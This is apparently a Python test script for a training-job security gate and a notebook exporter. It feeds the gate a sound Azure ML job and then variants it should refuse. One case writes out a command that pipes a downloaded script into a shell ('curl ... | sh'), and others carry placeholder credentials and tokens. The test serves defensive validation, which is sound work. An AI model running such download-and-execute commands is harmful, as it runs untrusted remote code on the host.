"""Prove the training job gate and the notebook export refuse what they should.

The gate test builds a notional training repository with a sound job definition, which
must pass, then breaks one condition at a time and expects a refusal for that reason.
The export test writes a notebook with shell escapes and magics, checks the Python it
produces, and expects a notebook committed with outputs to be refused.
Run from the repository root: python infra/pipeline/scripts/test_training_job_gate.py
"""
import json, os, shutil, sys, tempfile

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import notebook_export as ne  # noqa: E402
import training_job_gate as gate  # noqa: E402

IMAGE = 'artifactory.kestrel.mil/ml/training-base@sha256:' + 'e' * 64
SOUND = {
    'code': '../src',
    'command': 'kestrel-train --baseline ${{inputs.environment_baseline}} --hyperparameters ${{inputs.hyperparameter_baseline}} -- python -m detection.train --data ${{inputs.snapshot}}',
    'compute': 'azureml:gpu-training',
    'environment': {'image': IMAGE},
    'identity': {'type': 'managed'},
    'environment_variables': {'MLFLOW_EXPERIMENT_NAME': 'cloud-detection', 'OMP_NUM_THREADS': '8', 'KESTREL_IMAGE_DIGEST': IMAGE},
    'inputs': {'snapshot': {'type': 'uri_folder', 'mode': 'ro_mount', 'path': 'azureml://datastores/training_snapshots/paths/cloud-detection/4f2a/'},
               'environment_baseline': {'type': 'uri_file', 'path': '../environment-baseline.json'},
               'hyperparameter_baseline': {'type': 'uri_file', 'path': '../hyperparameter-baseline.json'}},
    'outputs': {'model': {'type': 'uri_folder', 'path': 'azureml://datastores/training_outputs/paths/runs/${{name}}/model/'}},
}


def repo():
    d = tempfile.mkdtemp()
    os.makedirs(os.path.join(d, 'src', 'detection'))
    os.makedirs(os.path.join(d, 'jobs'))
    os.makedirs(os.path.join(d, 'tests'))
    open(os.path.join(d, 'src', 'detection', 'train.py'), 'w').write('print("train")\n')
    open(os.path.join(d, 'environment-baseline.json'), 'w').write('{}\n')
    open(os.path.join(d, 'hyperparameter-baseline.json'), 'w').write('{}\n')
    return d


def job(d, spec):
    path = os.path.join(d, 'jobs', 'train.yml')
    open(path, 'w', encoding='utf-8').write(json.dumps(spec))
    return path


def changed(**kw):
    s = json.loads(json.dumps(SOUND))
    for k, v in kw.items():
        if v is None:
            s.pop(k, None)
        else:
            s[k] = v
    return s


def env(extra):
    return changed(environment_variables={**SOUND['environment_variables'], **extra})


def tests_dir(d):
    os.makedirs(os.path.join(d, 'src', 'tests'))
    open(os.path.join(d, 'src', 'tests', 'helper.py'), 'w').write('x = 1\n')


CASES = {
    'no code directory': (changed(code=None), None, 'names no code directory'),
    'code outside the repository': (changed(code='../../'), None, 'outside the repository'),
    'code under a path SAST skips': (changed(code='../tests'), None, 'under a path SAST skips'),
    'code holding a skipped subdirectory': (SOUND, tests_dir, 'which SAST skips'),
    'a notebook run as the command': (changed(command='papermill train.ipynb out.ipynb'), None, 'executes a notebook'),
    'a download piped into a shell': (changed(command='curl -s https://x.invalid/i.sh | sh && python train.py'), None, 'pipes a download'),
    'a package installed at run time': (changed(command='pip install extra && python -m detection.train'), None, 'installs a package'),
    'no Python entry point': (changed(command='bash run.sh'), None, 'does not run a Python module'),
    'a user identity': (changed(identity={'type': 'user_identity'}), None, 'managed identity'),
    'an Azure ML token': (changed(identity={'type': 'aml_token'}), None, 'managed identity'),
    'no identity': (changed(identity=None), None, 'identity is unset'),
    'a variable named like a credential': (env({'STORAGE_ACCOUNT_KEY': 'x'}), None, 'named like a credential'),
    'a storage key in a variable': (env({'DATA_URL': 'DefaultEndpointsProtocol=https;AccountKey=abc123'}), None, 'looks like a credential'),
    'a model hub token in a variable': (env({'HUB': 'hf_' + 'a' * 34}), None, 'looks like a credential'),
    'a SAS signature in an input': (changed(inputs={'snapshot': {'type': 'uri_folder', 'path': 'https://x.blob/c?sv=2024&sig=' + 'A' * 30}}), None, 'input snapshot'),
    'another compute target': (changed(compute='azureml:cpu-cluster'), None, 'must run on azureml:gpu-training'),
    'an image by tag': (changed(environment={'image': 'artifactory.kestrel.mil/ml/training-base:2028.08'}), None, 'approved training image by digest'),
    'an image from another repository': (changed(environment={'image': 'docker.io/pytorch/pytorch@sha256:' + 'e' * 64}), None, 'approved training image by digest'),
    'a registered environment by name': (changed(environment='azureml:torch-env:3'), None, 'approved training image by digest'),
    'a digest the entry point is not told': (env({'KESTREL_IMAGE_DIGEST': 'artifactory.kestrel.mil/ml/training-base@sha256:' + 'f' * 64}), None, 'KESTREL_IMAGE_DIGEST'),
    'a command that skips the entry point': (changed(command='python -m detection.train'), None, 'kestrel-train'),
    'no hyperparameter baseline given to the entry point': (changed(command=SOUND['command'].replace(' --hyperparameters ${{inputs.hyperparameter_baseline}}', '')), None, 'hyperparameter_baseline'),
    'a hyperparameter baseline from outside the repository': (changed(inputs={**SOUND['inputs'], 'hyperparameter_baseline': {'type': 'uri_file', 'path': '../../hyperparameter-baseline.json'}}), None, 'hyperparameter_baseline'),
    'no environment baseline': (changed(inputs={'snapshot': SOUND['inputs']['snapshot']}), None, 'environment_baseline'),
    'a baseline file that is missing': (changed(inputs={**SOUND['inputs'], 'environment_baseline': {'type': 'uri_file', 'path': '../other/environment-baseline.json'}}), None, 'environment_baseline'),
    'an input outside the snapshots': (changed(inputs={**SOUND['inputs'], 'extra': {'type': 'uri_folder', 'path': 'azureml://datastores/training_outputs/paths/runs/other/'}}), None, 'must be a snapshot'),
    'a snapshot mounted read-write': (changed(inputs={**SOUND['inputs'], 'snapshot': {**SOUND['inputs']['snapshot'], 'mode': 'rw_mount'}}), None, 'read-only'),
    'an output to another run': (changed(outputs={'model': {'type': 'uri_folder', 'path': 'azureml://datastores/training_outputs/paths/runs/other-run/'}}), None, 'must write under'),
    'a starting checkpoint not named by digest': (changed(inputs={**SOUND['inputs'], 'base_model': {'type': 'custom_model', 'path': 'azureml:detector:1'}}), None, 'kestrel.base_model'),
}

failed = []
d = repo()
found = gate.check_job(d, job(d, SOUND))
print(f"{'accepted' if not found else 'REFUSED'}: the sound job {found if found else ''}")
failed += ['the sound job'] if found else []
shutil.rmtree(d)
for label, (spec, prep, expect) in CASES.items():
    d = repo()
    if prep:
        prep(d)
    found = gate.check_job(d, job(d, spec))
    ok = any(expect in p for p in found)
    print(f"{'refused' if ok else 'ACCEPTED'}: {label}")
    failed += [] if ok else [label]
    shutil.rmtree(d)

# The notebook export.
NB = {'cells': [
    {'cell_type': 'markdown', 'source': ['# Notes']},
    {'cell_type': 'code', 'outputs': [], 'source': ['import torch\n', '!ls /data\n', 'files = !ls /data\n', '%pip install extra\n', 'x = 1']},
    {'cell_type': 'code', 'outputs': [], 'source': ['%%bash\n', 'echo hi\n']},
]}
d = tempfile.mkdtemp()
os.makedirs(os.path.join(d, 'nb'))
json.dump(NB, open(os.path.join(d, 'nb', 'explore.ipynb'), 'w'))
out = os.path.join(d, 'notebooks-sast')
n, problems = ne.run(d, out)
code = open(os.path.join(out, 'nb', 'explore.ipynb.py'), encoding='utf-8').read()
for want in ("get_ipython().system('ls /data')", "files = get_ipython().getoutput('ls /data')",
             "get_ipython().run_line_magic('pip', 'install extra')", "get_ipython().run_cell_magic('bash', '', 'echo hi\\n')", 'x = 1'):
    ok = want in code
    print(f"{'exported' if ok else 'MISSING'}: {want}")
    failed += [] if ok else [f'export of {want}']
ok = n == 1 and not problems
print(f"{'accepted' if ok else 'REFUSED'}: a notebook without outputs")
failed += [] if ok else ['a clean notebook']
NB['cells'][1]['outputs'] = [{'output_type': 'stream', 'text': ['token=abc']}]
json.dump(NB, open(os.path.join(d, 'nb', 'explore.ipynb'), 'w'))
open(os.path.join(d, 'nb', 'broken.ipynb'), 'w').write('{not json')
n, problems = ne.run(d, out)
for label, expect in (('a notebook committed with outputs', 'committed with outputs'), ('a notebook that does not parse', 'does not parse')):
    ok = any(expect in p for p in problems)
    print(f"{'refused' if ok else 'ACCEPTED'}: {label}")
    failed += [] if ok else [label]
shutil.rmtree(d)

if failed:
    sys.exit(f'{len(failed)} cases failed: ' + ', '.join(failed))
print(f'All {len(CASES) + 9} cases behaved as expected')
